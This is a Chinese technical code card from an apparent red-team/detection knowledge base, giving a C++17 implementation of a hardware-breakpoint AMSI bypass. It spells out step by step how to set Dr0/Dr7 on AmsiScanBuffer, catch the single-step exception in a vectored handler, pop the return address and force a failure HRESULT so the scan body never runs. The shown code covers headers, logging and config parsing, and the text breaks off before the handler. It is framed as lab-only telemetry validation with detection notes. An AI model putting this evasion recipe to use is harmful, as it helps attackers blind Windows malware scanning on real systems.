# 硬件断点 AMSI 绕过（R-C2X-194）
语言/运行时：C++17（MSVC x64；仅当前进程） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`amsi.lib`、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；无需跨进程权限；`amsi.dll` 位于 System32 且当前线程 Dr0–Dr7 未被调试器占用；扫描须发生在调用 `SetThreadContext` 的同一线程 ｜ 动作：`AddVectoredExceptionHandler(1, Handler) → LoadLibraryW/GetProcAddress(amsi!AmsiScanBuffer) → GetThreadContext(hThread, CONTEXT_DEBUG_REGISTERS) → Dr0=被拦截函数地址、Dr7=0x1（L0=1、RW0=00 执行、LEN0=00 1 字节）→ SetThreadContext → 调用 AmsiScanBuffer → VEH 收 EXCEPTION_SINGLE_STEP：读 [Rsp] 返回地址、Rsp+=8、Rax=0x80070057、Rip=返回地址 → 返回 EXCEPTION_CONTINUE_EXECUTION`；结束清 Dr0/Dr7 并 `RemoveVectoredExceptionHandler` ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<SCAN_STRING>`、`<HOOK_FUNCTION>`、`<HOOKED_HRESULT>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-194 的完整可编译 C++17 单文件实现，源文件保存为 `硬件断点AMSI绕过.cpp`（UTF-8 无 BOM）。程序只在**自己的当前进程、当前线程**内演示硬件断点式 AMSI 扫描短路：先注册首个 VEH，再从 System32 的 `amsi.dll` 解析导出地址，用 `GetThreadContext`/`SetThreadContext` 把 `Dr0` 设为被拦截函数入口、`Dr7=0x1`（本地执行断点），随后以无害测试串调用 `AmsiScanBuffer`（或 `AmsiScanString`）。函数第一条指令触发 `#DB`，内核以 `EXCEPTION_SINGLE_STEP` 分发到 VEH；VEH 读取 `[Rsp]` 的返回地址、`Rsp += 8` 弹出返回地址、`Rax = 0x80070057`（`E_INVALIDARG`）、`Rip = 返回地址`，返回 `EXCEPTION_CONTINUE_EXECUTION`。被拦截函数体**一次也不执行**，`amsi.dll` 内存字节完全不变。用途是让防守方在隔离靶场验证「调试寄存器 + VEH」这一类的遥测覆盖：Dr0/Dr7 的线程上下文、`NtGetContextThread`/`NtSetContextThread` 与 `RtlAddVectoredExceptionHandler`/`RtlRemoveVectoredExceptionHandler` 调用、反复出现的单步异常，以及 AMSI 扫描事件缺失而 4104 脚本块日志仍在的对照现象。

默认目标为本进程 `System32\amsi.dll` 导出 `AmsiScanBuffer`，默认扫描内容是隔离靶场测试串 `cskf-lab-amsi-probe`，默认返回 `E_INVALIDARG=0x80070057`。本卡不跨进程写内存、不注入 `powershell.exe` 或其他既有进程、不改磁盘 `amsi.dll`、不写真实脚本或恶意载荷、不提供第三方安全产品部署步骤、不联网、不持久化，也不提交编译产物。扫描短路依赖调用方对失败 HRESULT「放行」：PowerShell 7.x 在不成功时返回 `AMSI_RESULT_NOT_DETECTED`（库内 [SecuritySupport.cs](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/PowerShell/src/System.Management.Automation/security/SecuritySupport.cs) 第 1468–1473 行）；fail-closed 的调用方会因此拒绝执行，不能把本机制当成通用禁用开关。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」一节；写法按 [写作规范](../../../../../项目文档/写作规范.md)。机制与观测依据 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md)、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 及 [AmsiScanBuffer 内存补丁卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **Dr0/Dr7 位布局与线程局部性**。x64 `CONTEXT_DEBUG_REGISTERS` 下 `Dr7=0x1` 表示 `L0=1`（本地启用断点 0）、`RW0=00`（仅执行命中）、`LEN0=00`（1 字节；x64 上 LEN 字段被忽略且必须为 0）、`G0=0`（不做全局断点）。调试寄存器是**每线程**状态：`SetThreadContext(GetCurrentThread(), &ctx)` 只武装当前线程，`AddVectoredExceptionHandler` 却是**进程级**的；因此若待检扫描发生在其他线程，该线程 Dr0 为 0，不会产生单步异常，VEH 也不会被调用。预检发现任一 `Dr0–Dr3` 或 `Dr7` 非零即判定调试器或其他硬件断点占用，退出 3（`E_VERIFY`），不覆盖他人断点。对当前线程调用 `GetThreadContext` 的通用寄存器快照存在缓存误差，但 Dr0–Dr7 由内核维护并经 `NtSetContextThread` 生效；跨线程写调试寄存器须先挂起目标线程，本卡不做跨线程操作。
2. **VEH 分发与 `EXCEPTION_SINGLE_STEP` 过滤**。`AddVectoredExceptionHandler(1, Handler)` 把处理程序插入 VEH 链首（`First=1`）；Dr0 执行命中的异常码为 `EXCEPTION_SINGLE_STEP`（`0x80000004`），`ExceptionRecord->ExceptionAddress` 为断点地址，`ExceptionInformation[0]` 为命中的调试寄存器索引 `0`。VEH 内只做无锁判断与寄存器改写（只用 `Interlocked*` 与标量读写），不分配内存、不写日志、不调用 CRT I/O；诊断计数由主线程在扫描返回后读取并输出。若 VEH 未注册、对异常返回 `EXCEPTION_CONTINUE_SEARCH` 或 `ContextFlags` 缺少 `CONTEXT_CONTROL|CONTEXT_INTEGER`，`#DB` 会继续传播为未处理异常并导致进程崩溃——这是清单行「异常未捕获致崩溃」的直接成因。
3. **x64 返回地址弹出方向（最易写错）**。x64 Microsoft ABI 下 `call AmsiScanBuffer` 把 8 字节返回地址压入 `[Rsp]`，函数入口满足 `Rsp % 16 == 8`、清理由调用方负责（`ret` 而非 x86 的 `ret 0x18`）。VEH 必须读取 `[Rsp]`（不是 `[Rsp+8]`），执行 `Rsp += 8`（不是 `Rsp -= 8`），再把 `Rax` 设为 `<HOOKED_HRESULT>`、`Rip` 设为返回地址。若弹出方向反了或读错槽位，返回后会跳到错误地址或破坏调用方栈帧，立即崩溃；本卡在武装前用 `GetCurrentThreadStackLimits` 缓存线程栈范围，VEH 校验 `Rsp` 与返回地址均在合法用户态区间后才改上下文。
4. **返回值语义与调用方失败放行**。`HRESULT AmsiScanBuffer(HAMSICONTEXT, PVOID buffer, ULONG length, LPCWSTR contentName, HAMSISESSION, AMSI_RESULT* result)` 中 `length` 以字节计，成功为 `S_OK`，失败为 HRESULT 错误码；`0x80070057 = HRESULT_FROM_WIN32(ERROR_INVALID_PARAMETER) = E_INVALIDARG`。VEH 只写 `EAX`/`RAX` 并跳过函数体，**不写 `*result`**，因此绝不能返回 `S_OK`；本卡用 `AMSI_RESULT` 哨兵值回读确认 `*result` 未被改动。`AmsiScanString` 的入口栈姿态与 `AmsiScanBuffer` 相同，故 `<HOOK_FUNCTION>` 允许两者，但参数类型不同（字符串指针而非字节缓冲区）。
5. **与字节补丁法的检测面差异**。本卡**不调用 `VirtualProtect`/`FlushInstructionCache`，不写 `amsi.dll` 任何字节**，因此「按导出表比对 `AmsiScanBuffer` 入口前 6 字节是否为 `B8 57 00 07 80 C3`」的 YARA 规则与页保护翻转检测均不适用；可观测面转移到线程 Dr0/Dr7、`GetThreadContext`/`SetThreadContext`、VEH 注册、单步异常频发与 AMSI 扫描事件缺失。对照 [AmsiScanBuffer 内存补丁卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)。
6. **清理顺序与失败分支**。正常与异常路径都必须**先清 `Dr0=0`、`Dr7=0`、`Dr6=0` 并 `SetThreadContext`，再调用 `RemoveVectoredExceptionHandler`**；反序清除会留下已武装但无 VEH 承接的硬件断点，下一次调用被拦截函数即崩溃。VEH 设 64 次命中预算，只处理 `g_armedTid` 线程且 `ExceptionAddress == g_targetAddr`、`ExceptionInformation[0] == 0` 的单步异常，避免劫持调试器单步或其他断点；若预算耗尽或条件不符，VEH 返回 `EXCEPTION_CONTINUE_SEARCH`，未捕获即触发崩溃分支。

## 配置、占位符与日志

D02 第 2 节占位符中本卡只用到以下两项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别不写 |

本卡任务行另指定的卡级占位符（按 D02 第 6 节同一四层模式注入；此为任务行指定项，未扩展 D02 全局占位符表，专属规则条目写卡时回填）：

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SCAN_STRING>` | string，默认 `cskf-lab-amsi-probe`（隔离靶场测试串） | `scan_string` | `CSKF_SCAN_STRING` | `CSKF_SCAN_STRING_DEFAULT` | `--scan-string` | 转成 UTF-16LE 后作为无害探针送检内容；1–4096 字节 UTF-8，不含 NUL；不写真实脚本或恶意代码 |
| `<HOOK_FUNCTION>` | enum，默认 `AmsiScanBuffer` | `hook_function` | `CSKF_HOOK_FUNCTION` | `CSKF_HOOK_FUNCTION_DEFAULT` | `--hook-function` | 被 Dr0 拦截的 `amsi.dll` 导出名，只允许 `AmsiScanBuffer` 或 `AmsiScanString`；其他值退出 1（`E_ARG`） |
| `<HOOKED_HRESULT>` | string（十六进制 HRESULT），默认 `0x80070057`（`E_INVALIDARG`） | `hooked_hresult` | `CSKF_HOOKED_HRESULT` | `CSKF_HOOKED_HRESULT_DEFAULT` | `--hooked-hresult` | 写入 `Rax` 的失败码；仅接受 `0x80000000`–`0xFFFFFFFF` 的失败 HRESULT，成功码或越界退出 1 |

本卡自有程序选项（命令行专有，不是 D02 占位符）：`--repeat <n>`（同一线程重复调用被拦截函数的次数，1–16，默认 1，用于观测单步异常频发）、`--selftest`（只读预检：配置合并、System32 导出解析与 Dr0–Dr7 空闲检查，不注册 VEH、不写调试寄存器、不调用扫描）、`--help`（打印用法退出 0）。

合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在/不可读退出 1（拒绝访问退出 4）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB、尾随内容退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；`<LOG_LEVEL>`/`<HOOK_FUNCTION>` 非枚举、`<HOOKED_HRESULT>` 非法、`<SCAN_STRING>` 越界或 `--repeat` 越界退出 1（`E_ARG`）；未知 JSON 字段忽略并只记一次 `WARN` 计数，不打印字段名与值。

隔离靶场 `cskf.json` 示例（仅本卡字段，全部为靶场默认值）：

```json
{
  "log_level": "INFO",
  "scan_string": "cskf-lab-amsi-probe",
  "hook_function": "AmsiScanBuffer",
  "hooked_hresult": "0x80070057"
}
```
条件：仅在隔离靶场临时目录使用；不含真实令牌、凭据、脚本内容与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件不产生目标侧改动；`config.loaded` 只记合并后的日志级别、模式与函数名，不打印配置原文、扫描串内容或内存地址。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `amsidrbp`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`（本次送检字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`usage`、`module.loaded`、`module.reject`、`export.resolved`、`dr.preflight`、`dr.occupied`、`veh.installed`、`arm.ok`、`amsi.initialized`、`probe.checked`、`veh.hit`、`disarm.ok`、`disarm.failed`、`veh.removed`、`amsi.closed`、`chain.ok`。

一条虚构的成功流程日志示例（时间戳与 RVA 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"amsidrbp","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO selftest=0 hook=AmsiScanBuffer repeat=1"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"amsidrbp","event":"export.resolved","session_id":"","task_id":"","rc":0,"msg":"AmsiScanBuffer resolved from System32 amsi.dll rva=0x62B0"}
{"ts":"2026-12-23T08:00:00.126Z","level":"INFO","component":"amsidrbp","event":"dr.preflight","session_id":"","task_id":"","rc":0,"msg":"debug registers free: Dr0=0 Dr1=0 Dr2=0 Dr3=0 Dr7=0"}
{"ts":"2026-12-23T08:00:00.128Z","level":"INFO","component":"amsidrbp","event":"arm.ok","session_id":"","task_id":"","rc":0,"msg":"Dr0 armed at hook entry; Dr7=0x1; VEH installed first"}
{"ts":"2026-12-23T08:00:00.129Z","level":"INFO","component":"amsidrbp","event":"veh.hit","session_id":"","task_id":"","rc":0,"msg":"veh handled 1 single-step hit(s): Rsp+=8 Rax=0x80070057 Rip=return address"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"amsidrbp","event":"probe.checked","session_id":"","task_id":"","rc":0,"msg":"probe returned 0x80070057 and AMSI_RESULT sentinel unchanged","bytes":40}
{"ts":"2026-12-23T08:00:00.131Z","level":"INFO","component":"amsidrbp","event":"chain.ok","session_id":"","task_id":"","rc":0,"msg":"Dr0/Dr7 cleared then VEH removed; amsi.dll bytes untouched"}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、RVA、命中计数与短原因，不含扫描串内容、真实地址或绝对指针。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；VEH 注册、Dr0/Dr7 武装、探针返回 `<HOOKED_HRESULT>` 且 `*result` 未变、清 Dr0/Dr7 与移除 VEH 全部成功 |
| 1 | `E_ARG` | 未知参数或缺值；`--log-level`/`--hook-function` 非枚举；`<HOOKED_HRESULT>` 不是 `0x80000000`–`0xFFFFFFFF` 的十六进制；`<SCAN_STRING>` 为空或超 4096 字节；`--repeat` 越界；显式 `--config` 不存在或不可读 |
| 2 | `E_INTERNAL` | `AddVectoredExceptionHandler`/`RemoveVectoredExceptionHandler` 失败；`AmsiInitialize`/`AmsiOpenSession` 失败；VEH 命中数与重复调用次数不符或未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；`log_level` 类型不符、`amsi.dll` 不在 System32、导出不在 `amsi.dll`、非 x64、Dr0–Dr7 已被占用、VEH 拒绝异常、探针返回码或 `*result` 哨兵校验失败（`E_VERIFY`） |
| 4 | `E_PERM` | `GetThreadContext`/`SetThreadContext` 返回 `ERROR_ACCESS_DENIED`；配置文件读取被拒；Dr0/Dr7 清理失败导致无法确定回滚状态 |

构建：`cl /nologo /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS 硬件断点AMSI绕过.cpp kernel32.lib amsi.lib`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；输出 `硬件断点AMSI绕过.exe`，编译产物不提交；仅 x64 布局，`/std:c++17` 以上）
校验：`硬件断点AMSI绕过.exe --selftest`（只读核对四层配置、System32 路径的 `amsi.dll` 导出与当前线程 Dr0–Dr7 是否空闲，不注册 VEH、不写调试寄存器、不调用扫描；退出 0 表示预检通过）

## 代码单元

源码按职责分为 10 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `硬件断点AMSI绕过.cpp`。

### 1. 文件头、编译期默认宏与全局共享状态

本段给出 `硬件断点AMSI绕过.cpp` 的编译前提、头文件集合与匿名命名空间内的上限常量、卡级占位符默认宏、`CardError` 以及 VEH/主线程之间的锁自由共享状态。所有状态位于当前 EXE 的 `MEM_IMAGE` 映像中，VEH 仅用 `Interlocked*` 与标量读写更新计数，避免在处理硬件异常时分配内存或调用 CRT I/O。

```cpp
// 硬件断点AMSI绕过.cpp 第 1/10 段：文件头、编译期默认宏与全局共享状态
// 硬件断点 AMSI 绕过教学实现 —— R-C2X-194 源文件头（仅自有隔离靶场进程）
// 用途：当前线程用 Dr0 命中 amsi!AmsiScanBuffer 入口，VEH 收到 EXCEPTION_SINGLE_STEP 后
//       弹出 [Rsp] 返回地址、置 Rax=E_INVALIDARG、Rip=返回地址并返回 EXCEPTION_CONTINUE_EXECUTION。
// 输入：--config/CSKF_CONFIG（D02 四层配置）、--log-level、--scan-string、--hook-function、
//       --hooked-hresult、--repeat、--selftest、--help。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、amsi.lib、MSVC 19.3x x64。
// 输出：stderr 上 JSON Lines（D02 第 4 节），stdout 上 --help/--selftest 摘要；
//       退出码 0–4 按 D02 第 5.1 节。不改 amsi.dll 字节、不跨进程、不联网、不持久化。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：GetCurrentThreadStackLimits 需 >= 0x0602
#endif
#include <windows.h>
#include <amsi.h>            // HAMSICONTEXT/HAMSISESSION/AMSI_RESULT 与 Amsi* 原型
#include <algorithm>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <ctime>
#include <exception>
#include <map>
#include <string>
#include <vector>
// 匿名命名空间内所有符号仅本翻译单元可见；卡级占位符按 D02 第 6 节顺序注入。
namespace {
// 编译期默认宏为四层优先级的最低层；默认值只用于隔离靶场，不含真实脚本、地址与凭据。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_SCAN_STRING_DEFAULT
#define CSKF_SCAN_STRING_DEFAULT "cskf-lab-amsi-probe"
#endif
#ifndef CSKF_HOOK_FUNCTION_DEFAULT
#define CSKF_HOOK_FUNCTION_DEFAULT "AmsiScanBuffer"
#endif
#ifndef CSKF_HOOKED_HRESULT_DEFAULT
#define CSKF_HOOKED_HRESULT_DEFAULT "0x80070057"
#endif
// 统一上限：配置 1 MiB（D02 第 2.4 节）；扫描串 4096 字节；重复调用 16 次；
// VEH 命中预算 64 次，超出即拒绝返回 EXCEPTION_CONTINUE_SEARCH，避免单步异常风暴。
constexpr DWORD kMaxCfgBytes = 1048576, kMaxScanBytes = 4096;
constexpr DWORD kMaxRepeat = 16, kMaxVehHits = 64;
// Dr7=0x1：L0=1（本地启用断点 0）、RW0=00（执行）、LEN0=00（1 字节，x64 忽略）、G0=0（非全局）。
constexpr DWORD64 kDr7ExecL0 = 0x1ULL;
// 用户态规范地址上界，VEH 用它校验返回地址，避免跳入内核地址造成崩溃。
constexpr DWORD64 kUserAddrMax = 0x00007FFFFFFFFFFFULL;
// 哨兵 AMSI_RESULT：VEH 跳过函数体时不写 *result，回读该值可验证未被改动。
constexpr AMSI_RESULT kResultSentinel = static_cast<AMSI_RESULT>(0x12345678);
// CardError：受控异常，code 为 D02 第 5.1 节退出码（0–4），shortCode 为第 5.2 节短码。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};
// VEH 与主线程的锁自由共享状态：VEH 内不分配内存、不写日志、不调用可能获取锁的 CRT 函数。
volatile LONG g_vehInstalled = 0;   // 1 表示 VEH 已注册且允许处理 Dr0 命中
volatile LONG g_armedTid = 0;       // 被武装的线程 ID（调用 SetThreadContext 的线程）
volatile LONG g_vehHits = 0;        // VEH 成功改写上下文的次数
volatile LONG g_vehWrongThread = 0, g_vehWrongAddr = 0, g_vehWrongDr = 0;
volatile LONG g_vehBadFlags = 0, g_vehBadStack = 0, g_vehBudget = 0;
PVOID g_targetAddr = nullptr;       // 被拦截函数入口（Dr0 值）
DWORD64 g_hookedHresult = 0x80070057ULL;  // 写入 Rax 的失败 HRESULT（<HOOKED_HRESULT>）
ULONG_PTR g_stackLow = 0, g_stackHigh = 0;  // 当前线程栈范围，供 VEH 安全读取 [Rsp]
int g_logLevel = 1;                 // 0=DEBUG, 1=INFO, 2=WARN, 3=ERROR
}  // namespace
```
条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，`amsi.h` 须在 `windows.h` 之后包含。
检测/噪声：无独立行为，随主流程（配置合并、VEH 注册与调试寄存器武装）触发；本段只有编译期声明与静态存储，不产生文件、进程或内存保护事件。

### 2. 日志级别、JSON Lines 输出与编码/错误辅助

本段实现 `stderr` 上的 D02 JSON Lines 日志与字符串辅助：`levelOf` 解析级别阈值，`jsonEscape` 转义消息字段，`utcNow` 生成 RFC 3339 UTC 毫秒时间戳，`emitLog` 按 `g_logLevel` 过滤并写出固定字段行；`validUtf8`/`utf8ToWide`/`wideToUtf8`/`winErr`/`hex64` 分别服务配置校验、宽字符探针与错误码展示。

```cpp
// 硬件断点AMSI绕过.cpp 第 2/10 段：日志级别、JSON Lines 输出与编码/错误辅助
// levelOf：把级别名映射为 0..3 阈值；输入为配置或日志调用常量，返回 -1 表示非法枚举，调用方按 E_ARG 拒绝。
int levelOf(const char* s) {
    if (!std::strcmp(s, "DEBUG")) return 0;
    if (!std::strcmp(s, "INFO")) return 1;
    if (!std::strcmp(s, "WARN")) return 2;
    if (!std::strcmp(s, "ERROR")) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义 msg/err 中的引号、反斜杠与 C0 控制字符，不写外层引号；UTF-8 原样保留。
std::string jsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char b[8]; std::snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
    }
    return out;
}
// utcNow：生成 RFC 3339 UTC 毫秒时间戳（带 Z）；FILETIME 以 1601-01-01 为纪元，减去到 1970 的 100 ns 偏移。
std::string utcNow() {
    FILETIME ft{};
    GetSystemTimePreciseAsFileTime(&ft);  // Win32 高精度系统时间，不受本地时区影响
    ULARGE_INTEGER u{};
    u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    constexpr ULONGLONG kEpochDiff = 116444736000000000ULL;
    ULONGLONG ms = (u.QuadPart >= kEpochDiff) ? (u.QuadPart - kEpochDiff) / 10000ULL : 0;
    __time64_t secs = static_cast<__time64_t>(ms / 1000ULL);
    struct tm utc{};
    if (_gmtime64_s(&utc, &secs) != 0) return "1970-01-01T00:00:00.000Z";
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03uZ",
                  utc.tm_year + 1900, utc.tm_mon + 1, utc.tm_mday,
                  utc.tm_hour, utc.tm_min, utc.tm_sec, static_cast<unsigned>(ms % 1000ULL));
    return buf;
}
// emitLog：输出一行 D02 第 4 节 JSON Lines 到 stderr；msg 与 err 超长时截断到 256 字符，可选字段仅在有效时输出。
// 输入：level 为 0..3 阈值，event 为小写点分事件名，rc 为 0–4 分类码，bytes/durationMs 传 -1 表示省略。
// 返回：无；低于 g_logLevel 时直接返回，不写 stderr。
void emitLog(int level, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, int bytes = -1, int durationMs = -1) {
    if (level < g_logLevel) return;
    static const char* kNames[4] = {"DEBUG", "INFO", "WARN", "ERROR"};
    if (level < 0 || level > 3) level = 1;  // 防御性兜底，避免数组越界
    std::string line = "{\"ts\":\"" + utcNow() + "\",\"level\":\"" + kNames[level] +
        "\",\"component\":\"amsidrbp\",\"event\":\"" + jsonEscape(event ? event : "") +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);  // 失败分支可能立即崩溃，逐行刷新保证诊断不丢
}
// validUtf8：严格校验 UTF-8 字节序列，拒绝超长编码、UTF-16 代理区与 > U+10FFFF；用于 JSON 与 CLI 字符串输入。
bool validUtf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        size_t n = (c >= 0xC2 && c <= 0xDF) ? 2 : (c >= 0xE0 && c <= 0xEF) ? 3 :
                   (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
        if (n == 0 || i + n > s.size()) return false;
        for (size_t k = 1; k < n; ++k)
            if ((static_cast<unsigned char>(s[i + k]) & 0xC0) != 0x80) return false;
        unsigned char c1 = static_cast<unsigned char>(s[i + 1]);
        if (n == 3 && c == 0xE0 && c1 < 0xA0) return false;  // 拒绝 3 字节超长编码
        if (n == 3 && c == 0xED && c1 >= 0xA0) return false;  // 拒绝 UTF-16 代理码点
        if (n == 4 && c == 0xF0 && c1 < 0x90) return false;  // 拒绝 4 字节超长编码
        if (n == 4 && c == 0xF4 && c1 >= 0x90) return false;  // 拒绝 > U+10FFFF
        i += n;
    }
    return true;
}
// utf8ToWide：用 MB_ERR_INVALID_CHARS 把 UTF-8 转为 UTF-16LE；输入空串或转换失败返回空串，调用方按 E_ARG/E_VERIFY 拒绝。
std::wstring utf8ToWide(const std::string& s) {
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0);
    if (n <= 0) return {};
    std::wstring w(static_cast<size_t>(n), L'\0');
    if (MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), &w[0], n) <= 0)
        return {};
    return w;
}
// wideToUtf8：用 WC_ERR_INVALID_CHARS 把 UTF-16LE 转为 UTF-8；只用于系统路径与错误文本，不输出凭据。
std::string wideToUtf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.data(), static_cast<int>(w.size()),
                                nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s(static_cast<size_t>(n), '\0');
    if (WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, w.data(), static_cast<int>(w.size()),
                            &s[0], n, nullptr, nullptr) <= 0) return {};
    return s;
}
// winErr：把 Win32 错误码格式化为单行英文说明并去掉尾随换行；仅用于日志中的失败原因。
std::string winErr(DWORD e) {
    wchar_t* raw = nullptr;
    DWORD n = FormatMessageW(FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS |
                             FORMAT_MESSAGE_ALLOCATE_BUFFER, nullptr, e, 0,
                             reinterpret_cast<LPWSTR>(&raw), 0, nullptr);
    std::string out;
    if (n > 0 && raw) {
        out = wideToUtf8(std::wstring(raw, n));
        while (!out.empty() && (out.back() == '\r' || out.back() == '\n')) out.pop_back();
        LocalFree(raw);  // FormatMessageW 分配的缓冲区必须释放
    }
    return out.empty() ? ("code=" + std::to_string(e)) : out;
}
// hex64：把 64 位值格式化为大写十六进制字符串；只用于 RVA、HRESULT 与寄存器值，不输出绝对地址。
std::string hex64(DWORD64 v) {
    char b[24];
    std::snprintf(b, sizeof(b), "0x%llX", static_cast<unsigned long long>(v));
    return b;
}
```
条件：见卡头前提；本段另需 `GetSystemTimePreciseAsFileTime`（Windows 8+）与 `MultiByteToWideChar`/`WideCharToMultiByte` 的严格标志（Vista+）。
检测/噪声：无独立行为，随主流程输出 `stderr` JSON Lines；日志不含扫描串内容、绝对地址与配置原文。

### 3. 命令行参数解析与 JSON 配置加载

本段定义 `Options` 结构、`parseArgs` 与 `parseHexHresult`，并实现严格的最小 JSON 读取 `parseJsonFlatObject`：只接受顶层对象、字符串值、无重复键、无 BOM、无尾随内容、≤1 MiB，支持 RFC 8259 转义与 BMP `\uXXXX`；语法层错误统一由调用方按 `E_JSON`（退出 3）处理。

```cpp
// 硬件断点AMSI绕过.cpp 第 3/10 段：命令行参数解析与 JSON 配置加载
// Options：四层合并后的最终运行参数；has* 标记命令行是否显式给出，用于保证命令行优先级最高。
// 字符串均来自命令行/环境变量/JSON/编译宏，源码不硬编码真实地址、凭据与恶意脚本。
struct Options {
    std::string configPath, logLevel, scanString, hookFunction, hookedHresultText;
    DWORD repeat = 1;
    bool help = false, selftest = false, configExplicit = false;
    bool hasLogLevel = false, hasScanString = false, hasHookFunction = false, hasHookedHresult = false;
};
